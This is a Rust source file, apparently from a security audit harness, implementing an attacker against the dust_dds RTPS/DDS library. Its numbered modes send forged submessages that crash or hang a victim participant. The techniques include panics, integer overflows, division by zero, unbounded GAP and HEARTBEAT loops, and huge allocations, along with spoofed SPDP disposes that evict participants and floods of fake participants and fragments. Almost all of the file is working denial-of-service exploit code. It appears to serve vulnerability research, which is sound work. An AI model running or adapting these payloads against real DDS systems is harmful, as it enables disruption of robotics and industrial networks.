//! Attacker: real dust_dds participant (discovery/match + probe flow) plus
//! forged RTPS submessage injection. Modes per ../PLAN.md candidate matrix.
//!
//! env: PORT_USER (victim user-unicast port), PORT_META (victim meta-unicast)

use dust_dds::{
    domain::domain_participant_factory::DomainParticipantFactory,
    infrastructure::{
        listener::NO_LISTENER,
        qos::QosKind,
        qos_policy::{LivelinessQosPolicy, LivelinessQosPolicyKind},
        status::NO_STATUS,
        time::Duration,
        type_support::DdsType,
    },
};
use std::net::SocketAddr;
use std::time::Duration as StdDuration;

use dustdds_audit_harness::*;

const DOMAIN: i32 = 88;

#[derive(DdsType, Debug, Clone)]
pub struct Msg {
    #[dust_dds(key)]
    pub id: u32,
    pub text: String,
}

fn user_dst() -> SocketAddr {
    let port: u16 = std::env::var("PORT_USER").ok().and_then(|p| p.parse().ok()).unwrap_or_else(user_unicast);
    SocketAddr::from(([127, 0, 0, 1], port))
}
fn meta_dst() -> SocketAddr {
    let port: u16 = std::env::var("PORT_META").ok().and_then(|p| p.parse().ok()).unwrap_or_else(meta_unicast);
    SocketAddr::from(([127, 0, 0, 1], port))
}

type Dp = dust_dds::domain::domain_participant::DomainParticipant;

fn real_participant() -> (Dp, Box<dyn FnMut(u32, &str)>) {
    let factory = DomainParticipantFactory::get_instance();
    let dp = factory
        .create_participant(DOMAIN, QosKind::Default, NO_LISTENER, NO_STATUS)
        .expect("attacker participant");
    let topic = dp
        .create_topic::<Msg>("VulnData", "Msg", QosKind::Default, NO_LISTENER, NO_STATUS)
        .expect("topic");
    let publisher = dp.create_publisher(QosKind::Default, NO_LISTENER, NO_STATUS).expect("publisher");
    let writer = publisher
        .create_datawriter::<Msg>(&topic, QosKind::Default, NO_LISTENER, NO_STATUS)
        .expect("writer");
    let w = std::sync::Arc::new(std::sync::Mutex::new(writer));
    let w2 = w.clone();
    let wr = move |id: u32, text: &str| {
        w2.lock().unwrap().write(Msg { id, text: text.to_string() }, None).expect("write");
    };
    // probe flow: victim's `data` counter stalls if its executor dies/hangs
    std::thread::spawn(move || {
        let mut n: u32 = 0;
        loop {
            std::thread::sleep(StdDuration::from_millis(500));
            n += 1;
            let _ = w.lock().unwrap().write(Msg { id: 999_999, text: format!("probe-{}", n) }, None);
        }
    });
    (dp, Box::new(wr))
}

fn wait_discover(secs: u64) {
    std::thread::sleep(StdDuration::from_secs(secs));
}

fn main() {
    let mode = std::env::args().nth(1).unwrap_or_else(|| "help".into());
    match mode.as_str() {
        "baseline" => {
            let (_dp, mut write) = real_participant();
            wait_discover(6);
            for i in 0..10u32 {
                write(1000 + i, "benign");
                std::thread::sleep(StdDuration::from_millis(200));
            }
            eprintln!("BASELINE_WROTE 10");
            std::thread::sleep(StdDuration::from_secs(3));
        }

        // ---- D1: INFO_REPLY todo!() panic (blind, single packet) ----
        "d1" => {
            let pkt = assemble(make_prefix(1), &[info_reply_empty()]);
            let n = send_packet(&pkt, user_dst()).expect("send");
            eprintln!("D1 sent {} bytes -> {:?}", n, user_dst());
            std::thread::sleep(StdDuration::from_secs(3));
        }

        // ---- D2: NACKFRAG numBits=257 bitmap OOB panic (blind) ----
        "d2" => {
            let words = [0x8000_0000u32; 8];
            let pkt = assemble(
                make_prefix(2),
                &[nackfrag(SEDP_PUBS_READER, SEDP_PUBS_WRITER, 1, 1, 257, &words)],
            );
            let n = send_packet(&pkt, user_dst()).expect("send");
            eprintln!("D2 sent {} bytes (numBits=257)", n);
            std::thread::sleep(StdDuration::from_secs(3));
        }

        // ---- D3: SPDP string param length=0 underflow panic (blind, meta port) ----
        "d3" => {
            // minimal alive-ish SPDP with PID_DOMAIN_TAG (0x4014) string len=0
            let guid = {
                let mut g = make_prefix(3).to_vec();
                g.extend_from_slice(&PARTICIPANT_ENTITY);
                g
            };
            let params = vec![
                (0x0015, vec![2, 5, 0, 0]),                     // protocol version
                (0x0016, vec![0x01, 0x10, 0, 0]),               // vendor
                (0x0050, guid),                                 // participant guid
                (0x0058, vec![0, 0, 0, 0]),                     // builtin endpoints = 0
                (0x4014, vec![0, 0, 0, 0]),                     // DOMAIN_TAG: string len=0 -> underflow
            ];
            let payload = pl_cdr_params(&params);
            let pkt = assemble(
                make_prefix(3),
                &[data_sub(SPDP_READER, SPDP_WRITER, 1, None, Some(&payload))],
            );
            let n = send_packet(&pkt, meta_dst()).expect("send");
            eprintln!("D3 sent {} bytes -> {:?} (DOMAIN_TAG len=0)", n, meta_dst());
            std::thread::sleep(StdDuration::from_secs(3));
        }

        // ---- D4: GAP unbounded loop (after real match; builtin SEDP writer) ----
        "d4" => {
            let (dp, _w) = real_participant();
            wait_discover(6);
            let prefix = attacker_prefix(&dp);
            // writer_id = attacker's real SEDP publications writer; reader broadcast
            let pkt = assemble(
                prefix,
                &[gap(SEDP_PUBS_READER, SEDP_PUBS_WRITER, 1, i64::MAX, 0, &[])],
            );
            let n = send_packet(&pkt, user_dst()).expect("send");
            eprintln!("D4 sent {} bytes GAP [1, i64::MAX)", n);
            std::thread::sleep(StdDuration::from_secs(20));
        }

        // ---- D5: HEARTBEAT last=i64::MAX -> missing_changes().count() hang ----
        "d5" => {
            let (dp, _w) = real_participant();
            wait_discover(6);
            let prefix = attacker_prefix(&dp);
            let pkt = assemble(
                prefix,
                &[heartbeat(SEDP_PUBS_READER, SEDP_PUBS_WRITER, 1, i64::MAX, 1_000_000_000)],
            );
            let n = send_packet(&pkt, user_dst()).expect("send");
            eprintln!("D5 sent {} bytes HEARTBEAT last=i64::MAX", n);
            std::thread::sleep(StdDuration::from_secs(20));
        }

        // ---- D6: forge completion -> Vec::with_capacity(0xFFFFFFFF) (sn-scan) ----
        "d6" => {
            let (dp, _w) = real_participant();
            wait_discover(6);
            let prefix = attacker_prefix(&dp);
            let payload = [0u8; 16];
            // data_size=0xFFFFFFFF, fs=65535 -> expected = 65537
            // A: start=1 count=65535 ; B: start=65536 count=2 -> sum == expected
            // both frags share the same sn so completion check runs per matched sn.
            let mut subs: Vec<Vec<u8>> = Vec::new();
            for sn in 1..=40i64 {
                subs.push(datafrag(SEDP_PUBS_READER, SEDP_PUBS_WRITER, sn, 1, 65535, 65535, 0xFFFF_FFFF, &payload));
                subs.push(datafrag(SEDP_PUBS_READER, SEDP_PUBS_WRITER, sn, 65536, 2, 65535, 0xFFFF_FFFF, &payload));
            }
            let pkt = assemble(prefix, &subs);
            let n = send_packet(&pkt, user_dst()).expect("send");
            eprintln!("D6 sent {} bytes (40x completion pairs)", n);
            std::thread::sleep(StdDuration::from_secs(10));
        }

        // ---- D7: DATAFRAG fragment_size=0 -> division by zero (sn-scan 1..40) ----
        "d7" => {
            let (dp, _w) = real_participant();
            wait_discover(6);
            let prefix = attacker_prefix(&dp);
            let payload = [0u8; 8];
            // reliable reader requires sn == expected exactly; scan candidates.
            // whichever matches is pushed, then reconstruct() unconditionally
            // computes data_size/fragment_size -> division by zero.
            let subs: Vec<Vec<u8>> = (1..=40i64)
                .map(|sn| datafrag(SEDP_PUBS_READER, SEDP_PUBS_WRITER, sn, 1, 1, 0, 16, &payload))
                .collect();
            let pkt = assemble(prefix, &subs);
            let n = send_packet(&pkt, user_dst()).expect("send");
            eprintln!("D7 sent {} bytes (40x fs=0 sn-scan)", n);
            std::thread::sleep(StdDuration::from_secs(10));
        }

        // ---- D8: GAP explicit set {i64::MAX} then HEARTBEAT -> +1 overflow / bitmap OOB ----
        "d8" => {
            let (dp, _w) = real_participant();
            wait_discover(6);
            let prefix = attacker_prefix(&dp);
            // gap range [MAX-1, MAX) = 1 harmless iteration; explicit set {MAX}
            // poisons highest_received_change_sn = i64::MAX
            let pkt1 = assemble(
                prefix,
                &[gap(SEDP_PUBS_READER, SEDP_PUBS_WRITER, i64::MAX - 1, i64::MAX, 1, &[0x8000_0000])],
            );
            send_packet(&pkt1, user_dst()).expect("send d8 gap");
            eprintln!("D8 step1: GAP set={{i64::MAX}} sent");
            std::thread::sleep(StdDuration::from_secs(2));
            let pkt2 = assemble(
                prefix,
                &[heartbeat(SEDP_PUBS_READER, SEDP_PUBS_WRITER, 1, 1, 2_000_000_000)],
            );
            send_packet(&pkt2, user_dst()).expect("send d8 hb");
            eprintln!("D8 step2: HEARTBEAT count=2e9 sent");
            std::thread::sleep(StdDuration::from_secs(10));
        }

        // ---- D9 scan: single frag at <sn> with big payload (runner watches RSS) ----
        "d9scan" => {
            let (dp, _w) = real_participant();
            wait_discover(6);
            let prefix = attacker_prefix(&dp);
            let sn: i64 = std::env::args().nth(2).and_then(|a| a.parse().ok()).unwrap_or(1);
            let kb: usize = std::env::args().nth(3).and_then(|a| a.parse().ok()).unwrap_or(48);
            let payload = vec![0x41u8; kb * 1024];
            let pkt = assemble(
                prefix,
                &[datafrag(SEDP_PUBS_READER, SEDP_PUBS_WRITER, sn, 1, 1, 1, 0xFFFF_FFFF, &payload)],
            );
            send_packet(&pkt, user_dst()).expect("send");
            eprintln!("D9SCAN sn={} payload={}KB sent", sn, kb);
            // keep participant alive for the probe flow
            std::thread::sleep(StdDuration::from_secs(3600));
        }

        // ---- D9 hammer: n frags at <sn> with unique starting_num ----
        "d9hammer" => {
            let (dp, _w) = real_participant();
            wait_discover(6);
            let prefix = attacker_prefix(&dp);
            let sn: i64 = std::env::args().nth(2).and_then(|a| a.parse().ok()).unwrap_or(1);
            let n: u32 = std::env::args().nth(3).and_then(|a| a.parse().ok()).unwrap_or(2000);
            let kb: usize = std::env::args().nth(4).and_then(|a| a.parse().ok()).unwrap_or(8);
            let payload = vec![0x41u8; kb * 1024];
            eprintln!("D9HAMMER sn={} n={} x {}KB", sn, n, kb);
            let sock = std::net::UdpSocket::bind("127.0.0.1:0").expect("bind");
            for i in 0..n {
                let pkt = assemble(
                    prefix,
                    &[datafrag(SEDP_PUBS_READER, SEDP_PUBS_WRITER, sn, (i as u32) + 1, 1, 1, 0xFFFF_FFFF, &payload)],
                );
                sock.send_to(&pkt, user_dst()).expect("send");
                if i % 100 == 0 && i > 0 {
                    std::thread::sleep(StdDuration::from_millis(50));
                }
            }
            eprintln!("D9HAMMER sent {} fragments", n);
            std::thread::sleep(StdDuration::from_secs(3600));
        }

        // ---- D15 (new): ACKNACK base=i64::MIN -> writer side -1 overflow / silent DoS ----
        "d15" => {
            let (dp, _w) = real_participant();
            wait_discover(6);
            let prefix = attacker_prefix(&dp);
            // acknack: readerId = our builtin reader (victim's writer has its proxy),
            // writerId = victim's SEDP publications writer, base = i64::MIN, numBits=0
            let mut c = Vec::new();
            c.extend_from_slice(&SEDP_PUBS_READER);
            c.extend_from_slice(&SEDP_PUBS_WRITER);
            c.extend_from_slice(&sn_bytes(i64::MIN));
            c.extend_from_slice(&0u32.to_le_bytes());
            c.extend_from_slice(&1i32.to_le_bytes()); // count
            let sub = submsg(KIND_ACKNACK, 0x01, &c);
            let pkt = assemble(prefix, &[sub]);
            send_packet(&pkt, user_dst()).expect("send");
            eprintln!("D15 sent ACKNACK base=i64::MIN");
            std::thread::sleep(StdDuration::from_secs(10));
        }

        // ---- D11: forged SPDP dispose (inline PID_KEY_HASH) evicts real participant ----
        "d11ctrl" => {
            // control: dispose of a NONEXISTENT participant guid -> no effect
            let (dp, _w) = real_participant();
            wait_discover(6);
            let mut key = Vec::new();
            key.extend_from_slice(&make_prefix(0x9999));
            key.extend_from_slice(&PARTICIPANT_ENTITY);
            let iq = inline_qos(&[
                (0x0071, vec![0, 0, 0, 1]),
                (0x0070, key.clone()),
            ]);
            let pkt = assemble(
                make_prefix(0xBEEF),
                &[data_sub(SPDP_READER, SPDP_WRITER, 1, Some(&iq), None)],
            );
            let n = send_packet(&pkt, meta_dst()).expect("send");
            eprintln!("D11CTRL sent {} bytes (nonexistent guid)", n);
            std::thread::sleep(StdDuration::from_secs(15));
        }

        "d11" => {
            let (dp, _w) = real_participant();
            wait_discover(6);
            // target: the attacker's own real participant GUID (known to victim).
            // instance_handle = raw GUID bytes ([u8;16] via From<Guid>).
            // dispose semantics: PID_STATUS_INFO=[0,0,0,1] + PID_KEY_HASH=target GUID
            let mut key = Vec::new();
            key.extend_from_slice(&attacker_prefix(&dp));
            key.extend_from_slice(&PARTICIPANT_ENTITY);
            let iq = inline_qos(&[
                (0x0071, vec![0, 0, 0, 1]), // PID_STATUS_INFO = DISPOSED
                (0x0070, key.clone()),      // PID_KEY_HASH = target participant GUID
            ]);
            let pkt = assemble(
                make_prefix(0xBEEF), // fake source prefix — no identity check expected
                &[data_sub(SPDP_READER, SPDP_WRITER, 1, Some(&iq), None)],
            );
            let n = send_packet(&pkt, meta_dst()).expect("send");
            eprintln!("D11 sent {} bytes forged SPDP dispose (key hash = real participant)", n);
            std::thread::sleep(StdDuration::from_secs(15));
        }

        // ---- D12: SPDP participant injection leak ----
        "d12" => {
            let n: u32 = std::env::args().nth(2).and_then(|a| a.parse().ok()).unwrap_or(10000);
            eprintln!("D12 injecting {} fake SPDP participants", n);
            let sock = std::net::UdpSocket::bind("127.0.0.1:0").expect("bind");
            for i in 0..n {
                let pfx = make_prefix(0x7000_0000 + i as u64);
                let mut guid = pfx.to_vec();
                guid.extend_from_slice(&PARTICIPANT_ENTITY);
                let mut lease = Vec::new();
                lease.extend_from_slice(&i32::MAX.to_le_bytes());
                lease.extend_from_slice(&0x7fffffffu32.to_le_bytes());
                let params = vec![
                    (0x0015, vec![2, 5, 0, 0]),
                    (0x0016, vec![0x01, 0x10, 0, 0]),
                    (0x0050, guid),
                    (0x0058, vec![0, 0, 0, 0]),
                    (0x0002, lease),
                ];
                let payload = pl_cdr_params(&params);
                let pkt = assemble(
                    pfx,
                    &[data_sub(SPDP_READER, SPDP_WRITER, 1, None, Some(&payload))],
                );
                sock.send_to(&pkt, meta_dst()).expect("send");
                if i % 100 == 0 && i > 0 {
                    std::thread::sleep(StdDuration::from_millis(20));
                }
            }
            eprintln!("D12 sent {} injections", n);
            std::thread::sleep(StdDuration::from_secs(5));
        }

        // ---- D14: Liveliness dimension inversion (local proof) ----
        "d14" => {
            let off = LivelinessQosPolicy {
                kind: LivelinessQosPolicyKind::Automatic,
                lease_duration: dust_dds::infrastructure::time::DurationKind::Finite(Duration::new(10, 0)),
            };
            let req = LivelinessQosPolicy {
                kind: LivelinessQosPolicyKind::Automatic,
                lease_duration: dust_dds::infrastructure::time::DurationKind::Finite(Duration::new(100, 0)),
            };
            let cmp = off.partial_cmp(&req);
            eprintln!("D14 offered={:?} requested={:?}", off, req);
            eprintln!("D14 offered.partial_cmp(requested) = {:?}", cmp);
            // discovery rule (discovery_methods.rs:3295): writer < reader => INCOMPATIBLE
            if matches!(cmp, Some(std::cmp::Ordering::Less)) {
                println!("D14_BUG_CONFIRMED: offered(Automatic,10s) < requested(Automatic,100s) => rule flags INCOMPATIBLE, but spec says offered lease <= requested lease is COMPATIBLE");
                std::process::exit(0);
            } else {
                println!("D14_NOT_REPRODUCED");
                std::process::exit(1);
            }
        }

        other => {
            eprintln!("unknown mode: {}", other);
            std::process::exit(2);
        }
    }
}

/// dust_dds GuidPrefix is deterministic (domain_participant_factory.rs:378-397):
/// [interface IP (4B)][process PID native-endian (4B)][instance counter (4B)].
/// The attack process creates exactly one participant => instance = 0.
fn attacker_prefix(_dp: &Dp) -> [u8; 12] {
    let ip: [u8; 4] = (|| {
        let s = std::net::UdpSocket::bind("0.0.0.0:0").ok()?;
        s.connect("8.8.8.8:80").ok()?;
        let a = s.local_addr().ok()?;
        Some(match a.ip() {
            std::net::IpAddr::V4(v) => v.octets(),
            _ => [127, 0, 0, 1],
        })
    })()
    .unwrap_or([127, 0, 0, 1]);
    let pid = std::process::id().to_ne_bytes();
    [
        ip[0], ip[1], ip[2], ip[3], // host id
        pid[0], pid[1], pid[2], pid[3], // app id
        0, 0, 0, 0, // instance id (first participant)
    ]
}
